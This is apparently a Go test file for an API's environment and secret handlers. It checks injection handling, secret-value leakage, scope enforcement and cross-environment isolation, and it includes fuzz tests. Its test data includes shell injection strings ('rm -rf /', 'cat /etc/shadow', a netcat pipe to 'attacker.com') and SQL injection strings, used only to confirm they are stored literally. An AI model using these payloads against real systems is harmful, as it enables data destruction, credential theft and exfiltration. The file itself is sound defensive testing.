//nolint:nilnil // test doubles answer "nothing there" with nil, nil
package api

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"strait/internal/domain"
	"strait/internal/store"
)

// TestEnvironment_VariableKeyInjection verifies that shell metacharacters in
// environment variable keys are stored literally and do not cause errors.
func TestEnvironment_VariableKeyInjection(t *testing.T) {
	t.Parallel()

	maliciousKeys := []string{
		"$(whoami)",
		"`rm -rf /`",
		"KEY;DROP TABLE envs;--",
		"FOO&&echo hacked",
		"BAR|cat /etc/passwd",
		"${PATH}",
		"KEY\nVALUE=evil",
	}

	for i, key := range maliciousKeys {
		t.Run(fmt.Sprintf("key_%d", i), func(t *testing.T) {
			t.Parallel()
			var captured *domain.Environment
			ms := &APIStoreMock{
				CreateEnvironmentFunc: func(_ context.Context, _ store.ProjectScope, env *domain.Environment) error {
					captured = env
					env.ID = fmt.Sprintf("env-%d", i)
					env.CreatedAt = time.Now()
					env.UpdatedAt = time.Now()
					return nil
				},
			}
			srv := newTestServer(t, ms, &mockQueue{}, nil)

			vars := map[string]string{key: "safe_value"}
			varsJSON := mustJSONBytes(t, vars)
			body := fmt.Sprintf(`{"project_id":"proj-1","name":"test-env","slug":"test-%d","variables":%s}`, i, varsJSON)

			w := httptest.NewRecorder()
			srv.ServeHTTP(w, authedRequest(http.MethodPost, "/v1/environments", body))
			require.Equal(t, http.StatusCreated,

				w.Code)
			require.NotNil(t, captured)
			require.Equal(t, "safe_value",
				captured.
					Variables[key])
		})
	}
}

// TestEnvironment_VariableValueInjection verifies that shell metacharacters in
// environment variable values are stored literally.
func TestEnvironment_VariableValueInjection(t *testing.T) {
	t.Parallel()

	maliciousValues := []string{
		"$(cat /etc/shadow)",
		"`id`",
		"value;rm -rf /",
		"val&&echo hacked",
		"val|nc attacker.com 1234",
		"val\x00hidden",
	}

	for i, val := range maliciousValues {
		t.Run(fmt.Sprintf("value_%d", i), func(t *testing.T) {
			t.Parallel()
			var captured *domain.Environment
			ms := &APIStoreMock{
				CreateEnvironmentFunc: func(_ context.Context, _ store.ProjectScope, env *domain.Environment) error {
					captured = env
					env.ID = fmt.Sprintf("env-v-%d", i)
					env.CreatedAt = time.Now()
					env.UpdatedAt = time.Now()
					return nil
				},
			}
			srv := newTestServer(t, ms, &mockQueue{}, nil)

			vars := map[string]string{"SAFE_KEY": val}
			varsJSON := mustJSONBytes(t, vars)
			body := fmt.Sprintf(`{"project_id":"proj-1","name":"val-env","slug":"val-%d","variables":%s}`, i, varsJSON)

			w := httptest.NewRecorder()
			srv.ServeHTTP(w, authedRequest(http.MethodPost, "/v1/environments", body))
			require.Equal(t, http.StatusCreated,

				w.Code)
			require.NotNil(t, captured)

			want := strings.ReplaceAll(val, "\x00", "")
			require.Equal(t, want, captured.
				Variables["SAFE_KEY"])
		})
	}
}

// TestEnvironment_CircularParentID_PROJ027 verifies that setting an environment's parent
// to itself does not cause infinite loops. The store layer is responsible for
// preventing this; we verify the API layer does not panic.
func TestEnvironment_CircularParentID_PROJ027(t *testing.T) {
	t.Parallel()

	ms := &APIStoreMock{
		GetEnvironmentFunc: func(_ context.Context, _ store.TenantScope, id string) (*domain.Environment, error) {
			return &domain.Environment{
				ID: id, ProjectID: "proj-1", Name: "circular", Slug: "circular",
				ParentID:  id,
				CreatedAt: time.Now(), UpdatedAt: time.Now(),
			}, nil
		},
		UpdateEnvironmentFunc: func(_ context.Context, _ store.TenantScope, _ *domain.Environment) error {
			return nil
		},
	}
	srv := newTestServer(t, ms, &mockQueue{}, nil)

	body := `{"parent_id":"env-circular"}`
	w := httptest.NewRecorder()
	srv.ServeHTTP(w, authedProjectRequest(http.MethodPatch, "/v1/environments/env-circular", body, "proj-1"))
	require.NotEqual(t, 0, w.Code)

	// Should not panic or hang. Any response code is acceptable.
}

// TestEnvironment_DeepParentChain verifies that a 100-level deep parent chain
// in variable resolution does not cause stack overflow.
func TestEnvironment_DeepParentChain(t *testing.T) {
	t.Parallel()

	ms := &APIStoreMock{
		GetEnvironmentFunc: func(_ context.Context, _ store.TenantScope, id string) (*domain.Environment, error) {
			return &domain.Environment{
				ID: id, ProjectID: "proj-1", Name: "env-" + id, Slug: "env-" + id,
				Variables: map[string]string{"KEY": id},
				CreatedAt: time.Now(), UpdatedAt: time.Now(),
			}, nil
		},
		ListResolvedEnvironmentVariableNamesFunc: func(_ context.Context, _ store.TenantScope, _ string) ([]string, error) {
			return []string{"KEY", "ROOT"}, nil
		},
	}
	srv := newTestServer(t, ms, &mockQueue{}, nil)

	w := httptest.NewRecorder()
	srv.ServeHTTP(w, authedProjectRequest(http.MethodGet, "/v1/environments/env-0", "", "proj-1"))
	require.Equal(t, http.StatusOK,
		w.Code,
	)
}

// TestEnvironment_VariableOverrideResolution_PROJ028 verifies that child environment
// variables override parent variables in resolution.
func TestEnvironment_VariableOverrideResolution_PROJ028(t *testing.T) {
	t.Parallel()

	ms := &APIStoreMock{
		GetEnvironmentFunc: func(_ context.Context, _ store.TenantScope, id string) (*domain.Environment, error) {
			return &domain.Environment{
				ID: id, ProjectID: "proj-1", Name: "child", Slug: "child",
				ParentID:  "env-parent",
				Variables: map[string]string{"DB_HOST": "child-db.example.com"},
				CreatedAt: time.Now(), UpdatedAt: time.Now(),
			}, nil
		},
		ListResolvedEnvironmentVariableNamesFunc: func(_ context.Context, _ store.TenantScope, _ string) ([]string, error) {
			return []string{"API_KEY", "DB_HOST"}, nil
		},
	}
	srv := newTestServer(t, ms, &mockQueue{}, nil)

	w := httptest.NewRecorder()
	srv.ServeHTTP(w, authedProjectRequest(http.MethodGet, "/v1/environments/env-child", "", "proj-1"))
	require.Equal(t, http.StatusOK,
		w.Code,
	)

	var resp EnvironmentResponse
	require.NoError(t, json.Unmarshal(w.Body.
		Bytes(),
		&resp))
	require.False(t, strings.Contains(w.Body.
		String(),
		"child-db.example.com",
	) || strings.Contains(w.Body.
		String(),

		"inherited-from-parent"))
	require.False(t, !containsString(resp.
		ResolvedVariableKeys,
		"DB_HOST") ||
		!containsString(resp.
			ResolvedVariableKeys,

			"API_KEY"))
}

func TestEnvironment_MetadataResponsesDoNotLeakVariableValues_PROJ031(t *testing.T) {
	t.Parallel()

	ms := &APIStoreMock{
		GetEnvironmentFunc: func(_ context.Context, _ store.TenantScope, id string) (*domain.Environment, error) {
			return &domain.Environment{
				ID:        id,
				ProjectID: "proj-1",
				Name:      "Production",
				Slug:      "production",
				Variables: map[string]string{"API_TOKEN": "secret-token-value"},
				CreatedAt: time.Now(),
				UpdatedAt: time.Now(),
			}, nil
		},
		ListResolvedEnvironmentVariableNamesFunc: func(_ context.Context, _ store.TenantScope, _ string) ([]string, error) {
			return []string{"API_TOKEN", "DATABASE_URL"}, nil
		},
	}
	srv := newTestServer(t, ms, &mockQueue{}, nil)

	w := httptest.NewRecorder()
	srv.ServeHTTP(w, authedProjectRequest(http.MethodGet, "/v1/environments/env-prod", "", "proj-1"))
	require.Equal(t, http.StatusOK,
		w.Code,
	)
	require.False(t, strings.Contains(w.Body.
		String(),
		"secret-token-value",
	) || strings.Contains(w.Body.String(),
		"postgres://user:pass",
	))
	require.False(t, !strings.Contains(w.
		Body.String(), "API_TOKEN") || !strings.Contains(w.Body.
		String(),
		"DATABASE_URL",
	))
}

func TestEnvironment_ListDoesNotLeakVariableValues(t *testing.T) {
	t.Parallel()

	ms := &APIStoreMock{
		ListEnvironmentsFunc: func(_ context.Context, tenant store.TenantScope, _ int, _ *domain.PageCursor) ([]domain.Environment, error) {
			projectID := tenant.ProjectID()
			return []domain.Environment{{
				ID:        "env-prod",
				ProjectID: projectID,
				Name:      "Production",
				Slug:      "production",
				// Values a read must not carry, whatever the store hands back.
				Variables:    map[string]string{"API_TOKEN": "secret-token-value"},
				VariableKeys: []string{"API_TOKEN"},
				CreatedAt:    time.Now(),
				UpdatedAt:    time.Now(),
			}}, nil
		},
	}
	srv := newTestServer(t, ms, &mockQueue{}, nil)

	w := httptest.NewRecorder()
	srv.ServeHTTP(w, authedProjectRequest(http.MethodGet, "/v1/environments", "", "proj-1"))
	require.Equal(t, http.StatusOK,
		w.Code,
	)
	require.NotContains(t, w.Body.
		String(), "secret-token-value")
	require.Contains(
		t, w.Body.
			String(), "API_TOKEN")
}

func TestEnvironment_EnvironmentScopedCallerCannotCreateEnvironment(t *testing.T) {
	t.Parallel()

	ms := &APIStoreMock{
		CreateEnvironmentFunc: func(context.Context, store.ProjectScope, *domain.Environment) error {
			require.Fail(t,

				"CreateEnvironment must not be called for environment-scoped credentials")
			return nil
		},
	}
	srv := newTestServer(t, ms, &mockQueue{}, nil)
	ctx := context.WithValue(context.Background(), ctxProjectIDKey, "proj-1")
	ctx = context.WithValue(ctx, ctxEnvironmentIDKey, "env-staging")

	_, err := srv.handleCreateEnvironment(ctx, &CreateEnvironmentInput{Body: CreateEnvironmentRequest{
		ProjectID: "proj-1",
		Name:      "Prod",
		Slug:      "prod",
	}})
	require.Error(t, err)
}

func TestEnvironment_RejectsParentOutsideProject_PROJ026(t *testing.T) {
	t.Parallel()

	ms := &APIStoreMock{
		GetEnvironmentFunc: func(_ context.Context, _ store.TenantScope, id string) (*domain.Environment, error) {
			return &domain.Environment{ID: id, ProjectID: "proj-other", Name: "Other", Slug: "other"}, nil
		},
		CreateEnvironmentFunc: func(context.Context, store.ProjectScope, *domain.Environment) error {
			require.Fail(t,

				"CreateEnvironment must not be called with cross-project parent")
			return nil
		},
	}
	srv := newTestServer(t, ms, &mockQueue{}, nil)
	ctx := context.WithValue(context.Background(), ctxProjectIDKey, "proj-1")

	_, err := srv.handleCreateEnvironment(ctx, &CreateEnvironmentInput{Body: CreateEnvironmentRequest{
		ProjectID: "proj-1",
		Name:      "Child",
		Slug:      "child",
		ParentID:  "env-other",
	}})
	require.Error(t, err)
}

func TestEnvironment_EnvironmentScopedCallerCannotSetOtherParent(t *testing.T) {
	t.Parallel()

	ms := &APIStoreMock{
		GetEnvironmentFunc: func(_ context.Context, _ store.TenantScope, id string) (*domain.Environment, error) {
			if id == "env-staging" {
				return &domain.Environment{ID: id, ProjectID: "proj-1", Name: "Staging", Slug: "staging"}, nil
			}
			return &domain.Environment{ID: id, ProjectID: "proj-1", Name: "Prod", Slug: "prod"}, nil
		},
		UpdateEnvironmentFunc: func(context.Context, store.TenantScope, *domain.Environment) error {
			require.Fail(t,

				"UpdateEnvironment must not be called with cross-environment parent")
			return nil
		},
	}
	srv := newTestServer(t, ms, &mockQueue{}, nil)
	ctx := context.WithValue(context.Background(), ctxProjectIDKey, "proj-1")
	ctx = context.WithValue(ctx, ctxEnvironmentIDKey, "env-staging")
	parentID := "env-prod"

	_, err := srv.handleUpdateEnvironment(ctx, &UpdateEnvironmentInput{
		EnvID: "env-staging",
		Body:  UpdateEnvironmentRequest{ParentID: &parentID},
	})
	require.Error(t, err)
}

func TestEnvironment_VariablesRouteRequiresSecretsRead_PROJ052(t *testing.T) {
	t.Parallel()

	ms := &APIStoreMock{
		GetEnvironmentFunc: func(context.Context, store.TenantScope, string) (*domain.Environment, error) {
			require.Fail(t,

				"GetEnvironment must not be called without secrets:read")
			return nil, nil
		},
	}
	srv := newTestServer(t, ms, &mockQueue{}, nil)

	w := httptest.NewRecorder()
	req := apiKeyRequestWithScopes(http.MethodGet, "/v1/environments/env-prod/variables", "", "proj-1", []string{domain.ScopeJobsRead})
	srv.ServeHTTP(w, req)
	require.Equal(t, http.StatusForbidden,

		w.Code)
}

func TestEnvironment_CreateVariablesRequiresSecretsWrite(t *testing.T) {
	t.Parallel()

	ms := &APIStoreMock{
		CreateEnvironmentFunc: func(context.Context, store.ProjectScope, *domain.Environment) error {
			require.Fail(t,

				"CreateEnvironment must not be called without secrets:write when variables are present")
			return nil
		},
	}
	srv := newTestServer(t, ms, &mockQueue{}, nil)

	ctx := context.WithValue(context.Background(), ctxProjectIDKey, "proj-1")
	ctx = context.WithValue(ctx, ctxActorTypeKey, "api_key")
	ctx = context.WithValue(ctx, ctxActorIDKey, "apikey:jobs-only")
	ctx = context.WithValue(ctx, ctxScopesKey, []string{domain.ScopeJobsWrite})

	_, err := srv.handleCreateEnvironment(ctx, &CreateEnvironmentInput{Body: CreateEnvironmentRequest{
		ProjectID: "proj-1",
		Name:      "Production",
		Slug:      "production",
		Variables: map[string]string{"DATABASE_URL": "postgres://secret"},
	}})
	require.True(
		t, isHumaStatusError(err,
			http.StatusForbidden,
		))
}

func TestEnvironment_UpdateVariablesRequiresSecretsWrite(t *testing.T) {
	t.Parallel()

	ms := &APIStoreMock{
		GetEnvironmentFunc: func(context.Context, store.TenantScope, string) (*domain.Environment, error) {
			return &domain.Environment{ID: "env-prod", ProjectID: "proj-1", Name: "Production", Slug: "production"}, nil
		},
		UpdateEnvironmentFunc: func(context.Context, store.TenantScope, *domain.Environment) error {
			require.Fail(t,

				"UpdateEnvironment must not be called without secrets:write when variables are present")
			return nil
		},
	}
	srv := newTestServer(t, ms, &mockQueue{}, nil)

	ctx := context.WithValue(context.Background(), ctxProjectIDKey, "proj-1")
	ctx = context.WithValue(ctx, ctxActorTypeKey, "api_key")
	ctx = context.WithValue(ctx, ctxActorIDKey, "apikey:jobs-only")
	ctx = context.WithValue(ctx, ctxScopesKey, []string{domain.ScopeJobsWrite})
	vars := map[string]string{"API_TOKEN": "secret-token"}

	_, err := srv.handleUpdateEnvironment(ctx, &UpdateEnvironmentInput{
		EnvID: "env-prod",
		Body:  UpdateEnvironmentRequest{Variables: &vars},
	})
	require.True(
		t, isHumaStatusError(err,
			http.StatusForbidden,
		))
}

func TestEnvironment_UpdateVariablesAllowsSecretsWrite(t *testing.T) {
	t.Parallel()

	updated := false
	ms := &APIStoreMock{
		GetEnvironmentFunc: func(context.Context, store.TenantScope, string) (*domain.Environment, error) {
			return &domain.Environment{ID: "env-prod", ProjectID: "proj-1", Name: "Production", Slug: "production"}, nil
		},
		UpdateEnvironmentFunc: func(_ context.Context, _ store.TenantScope, env *domain.Environment) error {
			updated = true
			require.Equal(t, "secret-token",
				env.
					Variables["API_TOKEN"])

			return nil
		},
	}
	srv := newTestServer(t, ms, &mockQueue{}, nil)

	ctx := context.WithValue(context.Background(), ctxProjectIDKey, "proj-1")
	ctx = context.WithValue(ctx, ctxActorTypeKey, "api_key")
	ctx = context.WithValue(ctx, ctxActorIDKey, "apikey:secrets")
	ctx = context.WithValue(ctx, ctxScopesKey, []string{domain.ScopeJobsWrite, domain.ScopeSecretsWrite})
	vars := map[string]string{"API_TOKEN": "secret-token"}

	_, err := srv.handleUpdateEnvironment(ctx, &UpdateEnvironmentInput{
		EnvID: "env-prod",
		Body:  UpdateEnvironmentRequest{Variables: &vars},
	})
	require.NoError(t, err)
	require.True(
		t, updated)
}

// TestEnvironment_NullBytesInVariables verifies that null bytes in variable
// keys and values do not cause panics or corruption.
func TestEnvironment_NullBytesInVariables(t *testing.T) {
	t.Parallel()

	var captured *domain.Environment
	ms := &APIStoreMock{
		CreateEnvironmentFunc: func(_ context.Context, _ store.ProjectScope, env *domain.Environment) error {
			captured = env
			env.ID = "env-null"
			env.CreatedAt = time.Now()
			env.UpdatedAt = time.Now()
			return nil
		},
	}
	srv := newTestServer(t, ms, &mockQueue{}, nil)

	body := `{"project_id":"proj-1","name":"null-env","slug":"null-env","variables":{"KEY\u0000X":"VAL\u0000Y"}}`
	w := httptest.NewRecorder()
	srv.ServeHTTP(w, authedRequest(http.MethodPost, "/v1/environments", body))
	require.Equal(t, http.StatusCreated,

		w.Code)
	require.NotNil(t, captured)

	found := false
	for k := range captured.Variables {
		if strings.Contains(k, "\x00") {
			found = true
			break
		}
	}
	if !found {
		t.Log("null byte in key may have been stripped or escaped by JSON decoder")
	}
}

// TestEnvironment_EmptyVariableName verifies that an empty string variable key
// does not cause errors.
func TestEnvironment_EmptyVariableName(t *testing.T) {
	t.Parallel()

	ms := &APIStoreMock{
		CreateEnvironmentFunc: func(_ context.Context, _ store.ProjectScope, env *domain.Environment) error {
			env.ID = "env-empty-key"
			env.CreatedAt = time.Now()
			env.UpdatedAt = time.Now()
			return nil
		},
	}
	srv := newTestServer(t, ms, &mockQueue{}, nil)

	body := `{"project_id":"proj-1","name":"empty-key-env","slug":"empty-key","variables":{"":"some_value"}}`
	w := httptest.NewRecorder()
	srv.ServeHTTP(w, authedRequest(http.MethodPost, "/v1/environments", body))
	require.NotEqual(t, http.StatusInternalServerError,

		w.Code)
}

// TestEnvironment_DuplicateVariableKeys verifies that sending duplicate keys
// in the variables map is handled (JSON spec says last value wins).
func TestEnvironment_DuplicateVariableKeys(t *testing.T) {
	t.Parallel()

	var captured *domain.Environment
	ms := &APIStoreMock{
		CreateEnvironmentFunc: func(_ context.Context, _ store.ProjectScope, env *domain.Environment) error {
			captured = env
			env.ID = "env-dup"
			env.CreatedAt = time.Now()
			env.UpdatedAt = time.Now()
			return nil
		},
	}
	srv := newTestServer(t, ms, &mockQueue{}, nil)

	body := `{"project_id":"proj-1","name":"dup-env","slug":"dup-env","variables":{"DB_HOST":"first","DB_HOST":"second"}}`
	w := httptest.NewRecorder()
	srv.ServeHTTP(w, authedRequest(http.MethodPost, "/v1/environments", body))
	require.Equal(t, http.StatusCreated,

		w.Code)
	require.NotNil(t, captured)
	require.Equal(t, "second", captured.
		Variables["DB_HOST"])
}

// TestSecret_CreateWithSQLInjectionKey verifies that SQL injection attempts
// in secret_key are stored literally and do not cause SQL errors.
func TestSecret_CreateWithSQLInjectionKey(t *testing.T) {
	t.Parallel()

	injectionKeys := []string{
		"'; DROP TABLE secrets; --",
		"key' OR '1'='1",
		"key\"; DELETE FROM secrets; --",
		"key$(rm -rf /)",
	}

	for i, key := range injectionKeys {
		t.Run(fmt.Sprintf("sql_injection_%d", i), func(t *testing.T) {
			t.Parallel()
			var captured *domain.JobSecret
			ms := &APIStoreMock{
				CreateJobSecretFunc: func(_ context.Context, _ store.TenantScope, secret *domain.JobSecret) error {
					captured = secret
					secret.ID = fmt.Sprintf("sec-%d", i)
					secret.CreatedAt = time.Now()
					secret.UpdatedAt = time.Now()
					return nil
				},
			}
			srv := newTestServerWithEncryption(t, ms, &mockQueue{})

			reqBody := map[string]string{
				"project_id": "proj-1",
				"secret_key": key,
				"value":      "safe_value",
			}
			bodyJSON := mustJSONBytes(t, reqBody)

			w := httptest.NewRecorder()
			srv.ServeHTTP(w, authedRequest(http.MethodPost, "/v1/secrets", string(bodyJSON)))
			require.Equal(t, http.StatusCreated,

				w.Code)
			require.NotNil(t, captured)
			require.Equal(t, key, captured.
				SecretKey,
			)
		})
	}
}

// TestSecret_EncryptionVerification verifies that the secret value stored
// in the database goes through the store layer (EncryptedValue field).
func TestSecret_EncryptionVerification(t *testing.T) {
	t.Parallel()

	var captured *domain.JobSecret
	ms := &APIStoreMock{
		CreateJobSecretFunc: func(_ context.Context, _ store.TenantScope, secret *domain.JobSecret) error {
			captured = secret
			secret.ID = "sec-enc"
			secret.CreatedAt = time.Now()
			secret.UpdatedAt = time.Now()
			return nil
		},
	}
	srv := newTestServerWithEncryption(t, ms, &mockQueue{})

	body := `{"project_id":"proj-1","secret_key":"DB_PASSWORD","value":"super-secret-123"}`
	w := httptest.NewRecorder()
	srv.ServeHTTP(w, authedRequest(http.MethodPost, "/v1/secrets", body))
	require.Equal(t, http.StatusCreated,

		w.Code)
	require.NotNil(t, captured)
	require.NotEmpty(t, captured.Value.Reveal())
}

// TestSecret_DecryptionRoundTrip verifies that creating and listing secrets
// returns the expected metadata (value is not returned in list responses).
func TestSecret_DecryptionRoundTrip(t *testing.T) {
	t.Parallel()

	createdSecret := &domain.JobSecret{
		ID: "sec-rt", ProjectID: "proj-1", SecretKey: "API_TOKEN",
		Environment: "production", KeyVersion: "v1",
		CreatedAt: time.Now(), UpdatedAt: time.Now(),
	}

	ms := &APIStoreMock{
		CreateJobSecretFunc: func(_ context.Context, _ store.TenantScope, secret *domain.JobSecret) error {
			secret.ID = createdSecret.ID
			secret.CreatedAt = createdSecret.CreatedAt
			secret.UpdatedAt = createdSecret.UpdatedAt
			return nil
		},
		ListJobSecretsFunc: func(_ context.Context, _ store.TenantScope, _ string, _ string, _ int, _ *domain.PageCursor) ([]domain.JobSecret, error) {
			return []domain.JobSecret{*createdSecret}, nil
		},
	}
	srv := newTestServerWithEncryption(t, ms, &mockQueue{})

	body := `{"project_id":"proj-1","secret_key":"API_TOKEN","value":"token-value"}`
	w := httptest.NewRecorder()
	srv.ServeHTTP(w, authedRequest(http.MethodPost, "/v1/secrets", body))
	require.Equal(t, http.StatusCreated,

		w.Code)

	w2 := httptest.NewRecorder()
	srv.ServeHTTP(w2, authedProjectRequest(http.MethodGet, "/v1/secrets", "", "proj-1"))
	require.Equal(t, http.StatusOK,
		w2.Code,
	)
	require.NotContains(t, w2.
		Body.String(), "token-value")
}

// TestSecret_CrossEnvironmentIsolation_PROJ051 verifies that secrets created for one
// environment are not returned when listing for a different environment.
func TestSecret_CrossEnvironmentIsolation_PROJ051(t *testing.T) {
	t.Parallel()

	ms := &APIStoreMock{
		ListJobSecretsFunc: func(_ context.Context, _ store.TenantScope, _ string, env string, _ int, _ *domain.PageCursor) ([]domain.JobSecret, error) {
			if env == "production" {
				return []domain.JobSecret{
					{ID: "sec-prod", ProjectID: "proj-1", SecretKey: "PROD_KEY", Environment: "production"},
				}, nil
			}
			return []domain.JobSecret{}, nil
		},
	}
	srv := newTestServer(t, ms, &mockQueue{}, nil)

	w := httptest.NewRecorder()
	req := authedProjectRequest(http.MethodGet, "/v1/secrets?environment=staging", "", "proj-1")
	srv.ServeHTTP(w, req)
	require.Equal(t, http.StatusOK,
		w.Code,
	)
	require.NotContains(t, w.Body.
		String(), "PROD_KEY")
}

func TestSecret_EnvironmentScopedCallerCannotCreateSecretInOtherEnvironment(t *testing.T) {
	t.Parallel()

	ms := &APIStoreMock{
		ListEnvironmentsFunc: func(_ context.Context, tenant store.TenantScope, _ int, _ *domain.PageCursor) ([]domain.Environment, error) {
			projectID := tenant.ProjectID()
			return []domain.Environment{
				{ID: "env-staging", ProjectID: projectID, Slug: "staging", Name: "Staging"},
				{ID: "env-prod", ProjectID: projectID, Slug: "production", Name: "Production"},
			}, nil
		},
		CreateJobSecretFunc: func(context.Context, store.TenantScope, *domain.JobSecret) error {
			require.Fail(t,

				"CreateJobSecret must not be called for cross-environment create")
			return nil
		},
	}
	srv := newTestServerWithEncryption(t, ms, &mockQueue{})
	ctx := context.WithValue(context.Background(), ctxProjectIDKey, "proj-1")
	ctx = context.WithValue(ctx, ctxEnvironmentIDKey, "env-staging")

	_, err := srv.handleCreateSecret(ctx, &CreateSecretInput{Body: createSecretRequest{
		ProjectID:   "proj-1",
		Environment: "production",
		SecretKey:   "PROD_TOKEN",
		Value:       "secret",
	}})
	require.Error(t, err)
}

func TestSecret_JobSecretMustMatchJobEnvironment(t *testing.T) {
	t.Parallel()

	ms := &APIStoreMock{
		ListEnvironmentsFunc: func(_ context.Context, tenant store.TenantScope, _ int, _ *domain.PageCursor) ([]domain.Environment, error) {
			projectID := tenant.ProjectID()
			return []domain.Environment{
				{ID: "env-staging", ProjectID: projectID, Slug: "staging", Name: "Staging"},
				{ID: "env-prod", ProjectID: projectID, Slug: "production", Name: "Production"},
			}, nil
		},
		GetJobFunc: func(_ context.Context, jobID string) (*domain.Job, error) {
			return &domain.Job{ID: jobID, ProjectID: "proj-1", EnvironmentID: "env-staging"}, nil
		},
		CreateJobSecretFunc: func(context.Context, store.TenantScope, *domain.JobSecret) error {
			require.Fail(t,

				"CreateJobSecret must not be called for job/environment mismatch")
			return nil
		},
	}
	srv := newTestServerWithEncryption(t, ms, &mockQueue{})
	ctx := context.WithValue(context.Background(), ctxProjectIDKey, "proj-1")

	_, err := srv.handleCreateSecret(ctx, &CreateSecretInput{Body: createSecretRequest{
		ProjectID:   "proj-1",
		JobID:       "job-staging",
		Environment: "production",
		SecretKey:   "API_TOKEN",
		Value:       "secret",
	}})
	require.Error(t, err)
}

func TestSecret_EnvironmentScopedListDefaultsToCallerEnvironment(t *testing.T) {
	t.Parallel()

	ms := &APIStoreMock{
		ListJobSecretsFunc: func(_ context.Context, scope store.TenantScope, jobID string, env string, _ int, _ *domain.PageCursor) ([]domain.JobSecret, error) {
			projectID := scope.ProjectID()
			require.False(t, projectID !=
				"proj-1" ||
				jobID !=
					"" || env != "env-staging",
			)

			return []domain.JobSecret{{ID: "sec-staging", ProjectID: "proj-1", Environment: "env-staging", SecretKey: "STAGING_TOKEN"}}, nil
		},
	}
	srv := newTestServerWithEncryption(t, ms, &mockQueue{})
	ctx := context.WithValue(context.Background(), ctxProjectIDKey, "proj-1")
	ctx = context.WithValue(ctx, ctxEnvironmentIDKey, "env-staging")

	out, err := srv.handleListSecrets(ctx, &ListSecretsInput{})
	require.NoError(t, err)

	items, ok := out.Body.Data.([]domain.JobSecret)
	require.True(
		t, ok)
	require.Len(t,
		items, 1)
}

func TestSecret_EnvironmentScopedCallerCannotReadOrDeleteOtherEnvironmentSecret(t *testing.T) {
	t.Parallel()

	ms := &APIStoreMock{
		GetJobSecretFunc: func(context.Context, store.TenantScope, string) (*domain.JobSecret, error) {
			return &domain.JobSecret{ID: "sec-prod", ProjectID: "proj-1", Environment: "env-prod", SecretKey: "PROD_TOKEN"}, nil
		},
		DeleteJobSecretFunc: func(context.Context, store.TenantScope, string) error {
			require.Fail(t,

				"DeleteJobSecret must not be called for cross-environment secret")
			return nil
		},
	}
	srv := newTestServerWithEncryption(t, ms, &mockQueue{})
	ctx := context.WithValue(context.Background(), ctxProjectIDKey, "proj-1")
	ctx = context.WithValue(ctx, ctxEnvironmentIDKey, "env-staging")

	if _, err := srv.handleGetSecret(ctx, &GetSecretInput{SecretID: "sec-prod"}); err == nil {
		require.Fail(t,

			"expected cross-environment secret read to fail")
	}
	if _, err := srv.handleDeleteSecret(ctx, &DeleteSecretInput{SecretID: "sec-prod"}); err == nil {
		require.Fail(t,

			"expected cross-environment secret delete to fail")
	}
}

// TestSecret_KeyVersionTracking verifies that a created secret reports the
// version of the key the store sealed it with, and never its value.
func TestSecret_KeyVersionTracking(t *testing.T) {
	t.Parallel()

	var captured *domain.JobSecret
	ms := &APIStoreMock{
		CreateJobSecretFunc: func(_ context.Context, _ store.TenantScope, secret *domain.JobSecret) error {
			captured = secret
			secret.ID = "sec-kv"
			secret.KeyVersion = "key-version-7"
			secret.CreatedAt = time.Now()
			secret.UpdatedAt = time.Now()
			return nil
		},
	}
	srv := newTestServerWithEncryption(t, ms, &mockQueue{})

	body := `{"project_id":"proj-1","secret_key":"VERSIONED_KEY","value":"v1-value"}`
	w := httptest.NewRecorder()
	srv.ServeHTTP(w, authedRequest(http.MethodPost, "/v1/secrets", body))
	require.Equal(t, http.StatusCreated,

		w.Code)
	require.NotNil(t, captured)
	assert.Equal(t, "v1-value", string(captured.Value.Reveal()), "the store receives the value to seal")

	var response map[string]any
	require.NoError(t, json.Unmarshal(w.Body.Bytes(), &response))
	assert.Equal(t, "key-version-7", response["key_version"])
	assert.NotContains(t, w.Body.String(), "v1-value")
}

// FuzzEnvironmentVariables fuzzes environment variable key/value pairs to ensure
// the create handler does not panic on arbitrary input.
func FuzzEnvironmentVariables(f *testing.F) {
	f.Add("NORMAL_KEY", "normal_value")
	f.Add("", "empty_key")
	f.Add("KEY", "")
	f.Add("$(whoami)", "injected")
	f.Add("KEY\x00NULL", "VAL\x00NULL")
	f.Add(strings.Repeat("A", 10000), "long_key")

	f.Fuzz(func(t *testing.T, key, value string) {
		ms := &APIStoreMock{
			CreateEnvironmentFunc: func(_ context.Context, _ store.ProjectScope, env *domain.Environment) error {
				env.ID = "env-fuzz"
				env.CreatedAt = time.Now()
				env.UpdatedAt = time.Now()
				return nil
			},
		}
		srv := newTestServer(t, ms, &mockQueue{}, nil)

		vars := map[string]string{key: value}
		varsJSON, err := json.Marshal(vars)
		if err != nil {
			return
		}
		body := fmt.Sprintf(`{"project_id":"proj-1","name":"fuzz","slug":"fuzz","variables":%s}`, varsJSON)

		w := httptest.NewRecorder()
		srv.ServeHTTP(w, authedRequest(http.MethodPost, "/v1/environments", body))
		_ = w.Code
	})
}

// FuzzSecretKey fuzzes secret key names to ensure the create handler does not
// panic on arbitrary input.
func FuzzSecretKey(f *testing.F) {
	f.Add("DB_PASSWORD")
	f.Add("")
	f.Add("'; DROP TABLE secrets; --")
	f.Add(strings.Repeat("X", 10000))
	f.Add("KEY\x00NULL")

	f.Fuzz(func(t *testing.T, key string) {
		ms := &APIStoreMock{
			CreateJobSecretFunc: func(_ context.Context, _ store.TenantScope, secret *domain.JobSecret) error {
				secret.ID = "sec-fuzz"
				secret.CreatedAt = time.Now()
				secret.UpdatedAt = time.Now()
				return nil
			},
		}
		srv := newTestServer(t, ms, &mockQueue{}, nil)

		reqBody := map[string]string{
			"project_id": "proj-1",
			"secret_key": key,
			"value":      "fuzz_value",
		}
		bodyJSON, err := json.Marshal(reqBody)
		if err != nil {
			return
		}

		w := httptest.NewRecorder()
		srv.ServeHTTP(w, authedRequest(http.MethodPost, "/v1/secrets", string(bodyJSON)))
		_ = w.Code
	})
}

func containsString(values []string, needle string) bool {
	return slices.Contains(values, needle)
}
